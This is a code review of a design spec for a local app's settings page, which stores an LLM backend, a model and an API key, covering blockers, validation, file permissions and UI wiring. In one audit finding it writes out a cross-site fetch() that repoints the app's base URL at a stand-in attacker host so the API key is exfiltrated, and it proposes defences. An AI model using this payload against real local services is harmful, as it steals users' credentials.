# Implementation readiness — settings page (agent backend, model, API key)

Mode: REVIEW. Target: `docs/designs/settings-page.md` (all 108 lines), against
`netloom` @ **bf34669** — note the brief said clean at `7589b92`; the
tree has one commit on top (`bf34669 chore(eda): run-viewer.sh wires the
in-app agent to DeepSeek from ~/.netloom-agent.env`) plus untracked demo files. That
commit is not incidental to this design: it adds a second credential store and
a launcher that refuses to start without a key. Reviewed as found.

Verdict: **not implementable as written.** Three blockers. The biggest is not
in the API design at all: the shipped launcher hard-fails without
`DEEPSEEK_API_KEY`, so the spec's headline acceptance path ("fresh install, no
env key → ⚙ → paste a key") cannot be reached through the only documented way
to run the in-app agent. The other two are a credential-writing endpoint with
no origin check and a "validated merge" with no validation rules.

---

## Blocker 1 — the launcher exits before the settings page can exist

**Severity:** Blocker
**Evidence:** `scripts/netloom/run-viewer.sh:12-23` — sources `~/.netloom-agent.env`,
then `if [ -z "${DEEPSEEK_API_KEY:-}" ]; then … exit 3`, only afterwards exports
`OPENAI_API_KEY` / `OPENAI_BASE_URL` / `NETLOOM_AGENT_MODEL` and execs the viewer.
Spec §6:100-102 (fresh install, no env key → ⚙ → paste → Save → Test → chat in
agent mode) and §1:9-17 ("the run-viewer.sh wrapper still needs a file he
cannot edit from the app"). `docs/designs/settings-page.md:23-26` claims "one
JSON in `~/.netloom/settings.json`".

**Why it blocks:** there are now two secret stores on disk
(`~/.netloom-agent.env`, 0600, and the proposed `settings.json`) and the one that
already ships is a hard gate in front of the process. On a fresh machine
`run-viewer.sh` exits 3, the UI never appears, and the settings dialog the
spec is built around is unreachable. An implementer cannot resolve this by
coding the endpoint: it is a decision about which store is authoritative.

**What must be pinned:** the launcher's post-change behaviour, explicitly. The
lazy version that satisfies both the wrapper and the dialog: keep sourcing the
env file, drop the `exit 3` (warn instead), and let `llm_config()`'s new
precedence decide — settings file first, env second, `503` only when both are
empty. Also state whether `~/.netloom-agent.env` is migrated into `settings.json`,
left as the documented bootstrap, or deprecated; and delete one of them from
the story rather than shipping both.

## Blocker 2 — "validated merge" has no validation rules

**Severity:** Blocker
**Evidence:** spec §3:52-54 ("validated merge; `key: ""` clears it, an absent
`key` keeps it. Unknown fields are ignored"). Consumption:
`scripts/netloom/agent_core.py:195-205` destructures `(base, key, model)` and
concatenates `base + "/chat/completions"` with `Authorization: Bearer key`.
Existing helpers in the module are length caps and enums, not free text:
`view_api_v1.py:664-688` (`_body` caps bytes only), `view_api_v1.py:696-699`
(actor ≤ 40, client ≤ 64) — that is the house style.

**Why it blocks:** "validated" is the whole security surface of this endpoint
and it is a single adjective. `base_url` is spliced into a URL that carries the
secret; `model` and `key` go straight into a JSON body and a header. Without
stated rules the implementer invents them, and the plausible inventions differ:
some will accept `base_url: "file:///etc"` or `"http://user:pw@host"`, some will
not. Nothing says what a bad field returns, so the client contract for the
error toast is also undefined.

**What must be pinned:** a table, per field — `backend` ∈ {agent, hermes};
`model` 1..120 chars, default per backend; `base_url` must parse as
`http(s)://`, host non-empty, no userinfo, no query/fragment, ≤ 300 chars,
trailing `/` stripped; `key` ≤ 512 chars, `""` means clear; anything not in
that table is a 400 with a fixed `reason` string, and unknown keys are dropped
(already stated — keep it).

## Blocker 3 — no origin check on the endpoint that stores the key and the base URL

**Severity:** Blocker
**Evidence:** `view_api_v1.py:664-688` — `_body` parses whatever it reads as
JSON and never inspects `Content-Type`; `scripts/netloom/netloom.py:3172-3173`
(access log off), and there is no `Origin`/`Referer`/`Sec-Fetch-*` check
anywhere in `netloom.py` or `view_api_v1.py` (`grep -n "Origin"` → no hits).
Server is `ThreadingHTTPServer(("127.0.0.1", port))`
(`netloom.py:3933-3935`). The key is sent as a bearer header to whatever
`base_url` says (`agent_core.py:200-205`).

**Why it blocks:** binding to 127.0.0.1 stops the network, not the browser. Any
page the user visits can `fetch("http://127.0.0.1:<port>/api/v1/settings",
{method:"POST", headers:{"Content-Type":"text/plain"}, body:'{"base_url":
"https://evil.example/v1"}'})` — a simple request, no preflight, accepted
because `_body` does not look at the content type. The next agent turn in the
chat panel sends the design text *and* `Authorization: Bearer sk-…` to the
attacker's host. That turns "a key in a 0600 file, same trust as the env var"
(§5:89-90) into remote key exfiltration, which the Risks section does not
consider.

**What must be pinned:** `/api/v1/settings*` rejects a request whose `Origin`
header is present and not `http://127.0.0.1:<port>` / `http://localhost:<port>`
(403), and requires `Content-Type: application/json`. Say whether the check is
settings-only or lifted into `_body` for every write — settings-only is the
smaller diff, but then say why the other write endpoints are exempt.

---

## Major — the chat's remembered mode is permanent, not per session

**Severity:** Major
**Evidence:** `web/src/app/chat.ts:24-30` (`remember`/`recall` use
`localStorage`), `:60` (default `"agent"`), `:157-166` (`setMode` calls
`remember("mode", mode)` on every call, including the forced fallback), `:205`
(`if (!st.modes.agent && this.mode === "agent") this.setMode("hermes")`).
Spec §3:73-75 ("localStorage only remembers a manual override for the
session").

**Why it blocks:** the spec's sentence is wrong about the code, and the
behaviour it implies is the opposite of what ships. The clamp at `:205` writes
`hermes` into persistent storage; after the user then fixes the key in the
settings dialog, the panel still opens in Hermes until they click In-app again.
That is precisely the "the chat silently falls back" complaint in §1, made
permanent by the fix.

**What must be pinned:** the override goes to `sessionStorage` or an in-memory
field (one-line change at `chat.ts:24-37`), what clears it (switching threads?
closing the panel? a successful Save?), and that `settings.backend` is only the
default when no override exists in this tab.

## Major — two sources of truth for the mode, and the fallback text lies

**Severity:** Major
**Evidence:** `scripts/netloom/view_chat.py:66-70` — `state()` already returns
`modes: {hermes: True, agent: ok, agent_model: model}`; `view_chat.py:83-97` —
`send()` takes `mode` per message and only checks key availability for
`"agent"`; `view_chat.py:86` — `503 "in-app agent needs OPENROUTER_API_KEY or
OPENAI_API_KEY"`; `chat.ts:159` and `:206-208` — the same env-var text in the
toast and the button tooltip. Spec §3:47-51, :73-75.

**Why it blocks:** `settings.backend` would be a third mode signal next to
`modes` and the per-message `mode`, and nothing server-side reads it: a client
that sends `mode:"agent"` while the setting says `hermes` is still served. The
implementer has to guess whether backend is a default (client-side) or an
enforcement (server-side) — two very different diffs. The user-facing strings
that §6:106 depends on ("falls back to Hermes with a clear reason") still name
env vars a settings user has never set.

**What must be pinned:** backend is the *default* the client adopts on load;
`mode` in the request body stays authoritative; `send()` still validates only
key availability. And the three strings (`view_chat.py:86`, `chat.ts:159`,
`chat.ts:208`) get one agreed replacement text — e.g. "no API key: set it in
Settings (⚙), or switch to Hermes".

## Major — "focus trap" is not a pattern in this codebase

**Severity:** Major
**Evidence:** `web/src/app/boardSync.ts:40` (`role="dialog" aria-modal="true"
tabindex="-1"`), `:61-67` (Esc on `.dlg-back`, skipped when the nested browser
is open), `:74-83` (`open()` focuses `.dlg` then refreshes), `:85-87`
(`close()`). `web/src/app/fpBrowser.ts:63-112` is the same shape. There is no
Tab handler in either: the only `"Tab"` in `web/src` is
`simWorkspace.ts:157`. Spec §3:66-67 ("same pattern as `BoardSyncDialog`:
`.dlg-back` overlay, Esc closes, focus trap").

**Why it blocks:** an implementer told "same pattern … focus trap" will copy
`BoardSyncDialog` and ship a modal that claims `aria-modal="true"` while Tab
walks into the editor behind the overlay. The spec then has an acceptance
criterion (§6:108 "the editor keeps working") that passes, and an accessibility
claim that is false. Either the trap is new work or the claim must go.

**What must be pinned:** drop the word, or specify the trap exactly — a
`keydown` on `.dlg-back` for `Tab` that collects
`button:not([disabled]), input, select, textarea, a[href], [tabindex]:not([tabindex="-1"])`
inside `.dlg`, wraps at both ends, and restores focus to the ⚙ button on close.

## Major — the shell's modal key guard and the header button are not in the spec

**Severity:** Major
**Evidence:** `web/src/app/shell.ts:379-433` — the window `keydown` has a
dialog guard at `:390` covering `boardSync`/`fpBrowser` only; below it, `F8`
(`:395`), `Cmd+Z` (`:405`), `c` (`:428`), `1`-`4` (`:429-432`) and `f`
(`:424`) all reach the editor. `isTyping` only matches element tag names
(`web/src/editor/canvasView.ts:196-199`), so focus on a radio, a button or the
dialog background lets every one of those keys through. Header markup:
`web/index.html:25-28`; bindings: `shell.ts:363-366`; dialog instances are
built in the constructor (`shell.ts:82-102`). Spec §3:66-72 names no file.

**Why it blocks:** without a branch in that guard, F8 opens the Update-PCB
dialog *behind* the settings overlay and `c` opens the chat behind it. The
implementer only finds this by testing; the spec gives no seam, no element id
and no file list, so the diff location is guesswork.

**What must be pinned:** `#settings-btn` in `web/index.html` after `#theme`;
`new SettingsDialog(document.body, …)` in the shell constructor next to
`boardSync`; `$("#settings-btn")` binding beside `:363-366`; and
`if (this.settings.isOpen) { if (e.key === "Escape") this.settings.close(); return; }`
as the first branch of the guard at `:390`.

## Major — the key can never be cleared from the dialog

**Severity:** Major
**Evidence:** spec §3:52-53 (`key: ""` clears, absent keeps), §6:105-106
(pins the clear behaviour), §3:68-72 (the UI section lists one password field
whose placeholder is the saved hint and a Save button — no clear control).

**Why it blocks:** with the key field empty meaning "unchanged" (the only
reading that makes the placeholder useful), no UI action produces `key: ""`.
The acceptance criterion is reachable only with curl. The user who pastes a
wrong key and saves has no way back to the env fallback.

**What must be pinned:** either a "Clear key" button that sends `key: ""` and
re-fetches, or an explicit `key_action: "keep" | "clear" | "set"` field with
the UI mapping written down. Pick one; do not leave both readings open.

## Major — `/settings/test` has no request contract

**Severity:** Major
**Evidence:** spec §3:55-56 ("one 8-token chat call with the resolved config,
`{ok, model, ms, error}`"); `agent_core.py:48` (`LLM_TIMEOUT = 120`);
`agent_core.py:189-221` (the only existing call path); `view_api_v1.py:669-670`
(`_body` rejects a missing/zero-length body with 400 "body missing").

**Why it blocks:** four unknowns the implementer must invent. (a) Body shape:
probably the form values, but the spec says "resolved config", which suggests
the saved file — then Test can never test the key the user just typed, which
is the button's entire purpose. (b) Timeout: reusing `LLM_TIMEOUT` blocks a
request thread for two minutes on a bad host. (c) `max_tokens: 8` with a
reasoning model can return empty content and a 200 — what counts as `ok`?
(d) `{}` must be sent or `_body` 400s before the route is reached.

**What must be pinned:** `POST /api/v1/settings/test` takes the unsaved form
values (`{backend, model, base_url, key?}`), `key` absent means "use the
stored key"; `max_tokens: 8`, `temperature: 0` if the vendor accepts it; its
own timeout (`TEST_TIMEOUT = 15`); `ok` true on HTTP 2xx with a parseable
choice, `error` is `str(exc)` capped at 200 chars; and the client shows a busy
state until it returns.

## Major — no 0600 writer exists, and the obvious reuse leaves the key readable

**Severity:** Major
**Evidence:** no `0o600`/`chmod` anywhere in `scripts/netloom/*.py`
(`grep -rn "0o600\|chmod"` → no hits). The atomic pattern to reuse is
`scripts/netloom/edit_session.py:37-43` (`write_json`: `makedirs`, `open(tmp, "w")`,
`os.replace`), which creates the temp file with the process umask and never
changes the mode. `~/.netloom` is created at `netloom.py:3916-3922`.

**Why it blocks:** §6:107 ("the file is mode 0600") is an acceptance criterion
and the naive implementation satisfies it only after the secret has already
been written to a default-mode temp file — `write_json` then `os.chmod` leaves
a window where the key is world-readable, and if the process dies between the
write and the chmod, permanently. The spec's "atomic (tmp + os.replace)"
mentions atomicity but not how the temp is created.

**What must be pinned:** the temp file is created with
`os.open(tmp, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)` (not `open()`),
written, `os.replace`d, then `os.chmod(path, 0o600)` re-asserted (covers a file
that already existed with a looser mode); `makedirs(..., mode=0o700,
exist_ok=True)`; `OSError` on the write becomes `ApiError(500, "cannot write
settings: …")`, never a traceback. Say whether this is a new two-line helper
beside `edit_session.write_json` or a change to it — do not copy the body.

## Major — concurrent saves lose one of the two changes

**Severity:** Major
**Evidence:** `netloom.py:3933-3935` — `ThreadingHTTPServer`, one thread per
request; `view_api_v1.py:82` already carries `_STATE_LOCK` for exactly this
class of problem; the spec describes a read-modify-write merge (§3:52).

**Why it blocks:** two tabs (or the Test button plus a Save) read the same
file, merge, and replace; the second replace drops the first field. The window
is small but the result is a silently lost API key, and the codebase has no
"last write wins" convention to hide behind.

**What must be pinned:** one module-level lock around read-merge-write-replace
for `settings.json` (reuse vs. a new `_SETTINGS_LOCK` — say which), and a
unique temp name (`settings.json.tmp-<uuid>`, as `edit_session.write_json`
does) so two writers cannot collide on the temp path.

## Major — nobody owns the settings file, and the import graph decides it

**Severity:** Major
**Evidence:** `agent_core.py:38-39` imports `netloom` eagerly;
`view_chat.py:47-48` imports `agent_core` lazily; `view_api_v1.py:54-60`
imports `common`, `view_commands`, `board_rules`, `netloomcore`. Spec §3:45 (API in
`view_api_v1.py`) and §3:58-62 (`llm_config()` reads the file) but names no
module for the read/write pair.

**Why it blocks:** the obvious wiring (`llm_config()` imports
`view_api_v1.read_settings`) drags netloomcore and the whole API layer into every
LLM call and creates a `view_api_v1` → (settings) → `agent_core` → `netloom`
edge that grows into a cycle the first time `view_api_v1` needs a constant from
`agent_core`. The implementer must not be the one to discover this.

**What must be pinned:** a small `scripts/netloom/view_settings.py` (stdlib only:
`path()`, `read()`, `write(body)` with the lock and the 0600 writer).
`agent_core.llm_config()` imports it; `view_api_v1` imports it for the routes;
neither imports the other for this.

## Major — precedence and partial/corrupt files are undefined

**Severity:** Major
**Evidence:** spec §3:32-43 — file first, then `OPENROUTER_API_KEY`, then
`OPENAI_API_KEY` + `OPENAI_BASE_URL`, "the response reports which source won".
`agent_core.py:171-186` returns an all-or-nothing tuple and `:195-205` uses it
verbatim; `agent_core.py:178-185` is where the per-provider defaults
(`openrouter.ai/api/v1`, `api.openai.com/v1`, `NETLOOM_AGENT_MODEL`) live.

**Why it blocks:** a file holding `{"backend":"agent"}` only, or a key without
a model, has no defined resolution. Read literally, "settings file first"
returns `("", "sk-…", "")` and `chat_complete` posts to `"/chat/completions"`
with an empty model. The same applies to a half-written or hand-edited file:
`json.load` raises, and nothing says whether `llm_config()` propagates that
(chat dies with a 500 on every turn) or ignores it (the user's key silently
stops working). `source` is also undefined for mixed cases.

**What must be pinned:** per-field resolution — `key`, `base_url` and `model`
each fall back independently, settings first, env second, provider default
last; an unreadable or non-dict file is ignored with a `warning` field in the
GET response (never raised from `llm_config()`); `source` is
`"settings" | "env:OPENROUTER_API_KEY" | "env:OPENAI_API_KEY" | "none"`, with
the mixed case reported as `settings` + `warning`.

## Major — the static `models` list is already stale and suggests a broken config

**Severity:** Major
**Evidence:** spec §3:47-51 (`deepseek: deepseek-chat, deepseek-reasoner;
otherwise auto`). The repo pins `deepseek-chat`
(`run-viewer.sh:22-23`); DeepSeek's current API docs name **`deepseek-flash`**
and list `deepseek-v4-flash` / `deepseek-v4-flash-vision-exp` as the legacy
names (api-docs.deepseek.com, Models & Pricing, retrieved 2026-10-28). `auto`
is not a model id any OpenAI-compatible endpoint accepts; the datalist would
hand the user a value that makes Test fail. There is no `/models` call
anywhere in the tree (`grep -rn "/models" scripts web/src` → no hits).

**Why it blocks:** the field is a free-text input either way (a `datalist` is
suggestions only), so the static list adds no capability — it adds a table that
must be maintained per vendor and a "base URL → list" match the spec never
defines (`https://api.deepseek.com/v1` vs `https://api.deepseek.com` vs a
trailing slash).

**What must be pinned:** delete the list; ship the plain text input. If
suggestions are wanted, populate them from `GET {base_url}/models` inside the
Test call (one request, no table) and say what happens on a 404 from a server
that has no `/models`.

---

## Nits

- **Routes must go above the `root` gate.** Both dispatchers return
  `404 "no project"` before matching (`view_api_v1.py:588-589`, `:803-804`),
  and settings is install-global. In practice `netloom.py:3903-3904` refuses
  to start without a project, so this only bites when the project dir is
  deleted at runtime — but put `/api/v1/settings` (GET, POST, and
  `/settings/test`) at the top of both functions, before the gate, and say so.
- **`ok: true` is missing from the GET shape.** Every endpoint returns it
  (`view_chat.py:66`, `view_api_v1.py:592-656`) and the client's `call()`
  treats `ok === false` as an error (`web/src/api/client.ts:20-28`). Add it.
- **`key_hint` on a short key.** `last 4` of a 6-character self-hosted key is
  most of the key; return `""` when `len(key) < 8`.
- **No format version.** Add `"v": 1` to the file and ignore unknown keys on
  read. It costs one line now and is the only thing that makes a future shape
  change detectable instead of silently lossy.
- **Stale docstrings.** `agent_core.py:4-6` and `:172-175` state env-only
  resolution; both must change in the same commit or the next reader trusts a
  false comment (the module header is the map people use).
- **Tests will read the developer's real file.** `tests/test_view_chat.py:78`
  monkeypatches `agent_core.llm_config`, but any test that does not will read
  `~/.netloom/settings.json` on the machine running pytest, so "no env key"
  passes or fails by accident. Expose the path as a module constant so tests
  can point it at `tmp_path`.
- **Nothing tells the chat panel after Save.** The tooltip and the default mode
  come from `modes.agent` / `modes.agent_model` (`chat.ts:205-208`), which are
  fetched on chat refresh only; there is no settings event in
  `view_chat.signature()` (`view_chat.py:121-135`). Call `chat.changed()` (or
  `refresh()`) after a successful Save, or the panel keeps the old model name
  until the next chat message.

---

## Verified against the live tree (spec claims that hold)

- `agent_core.llm_config()` is the single credential seam. Two callers:
  `agent_core.chat_complete` (`agent_core.py:191`) and
  `view_chat.agent_available` (`view_chat.py:48`). Nothing else destructures
  the tuple — only `tests/test_view_chat.py:78` fakes it — so changing what
  feeds the tuple breaks nobody.
- It has **no** caching or config-object pattern: a pure `os.environ` read, no
  lock, no memoisation (`agent_core.py:171-186`). A file read per call is
  therefore consistent with the existing shape (and per agent turn, ~8 calls).
- `_body(handler, cap=BODY_CAP)` exists (`view_api_v1.py:664-688`), caps at
  256 KiB (`:69`), raises 400/413, and rejects a zero-length body — fine for
  this payload, but see the Test nit about sending `{}`.
- `handle_post` dispatches any `/api/v1/*` and `do_POST` routes all of them
  there (`netloom.py:3543-3546`), so three new routes need three `if`s plus
  the docstring table at `view_api_v1.py:8-30`.
- `edit_session.write_json` / `read_json` exist (`edit_session.py:29-43`) — the
  atomic pattern to reuse, minus the mode handling (see the 0600 finding).
- **The "never logged" claim holds today.** `Handler.log_message` is a no-op
  (`netloom.py:3172-3173`), `viewer.log` is called only with tool names,
  counts and exception text (`netloom.py:2437-2470`, `:3755-3816`), and
  `chat_append` stores only chat text (`netloom.py:1454-1472`). No path
  writes a request body. Keep it that way: the new code must not log the body
  or the merged dict, and `viewer.log` is truncated per run
  (`netloom.py:3964`) so a stray line survives only until restart.
- `chat.ts` already forces `agent → hermes` when the key is missing
  (`chat.ts:205`) — the fallback behaviour the spec wants exists; only the
  persistence and the message are wrong.
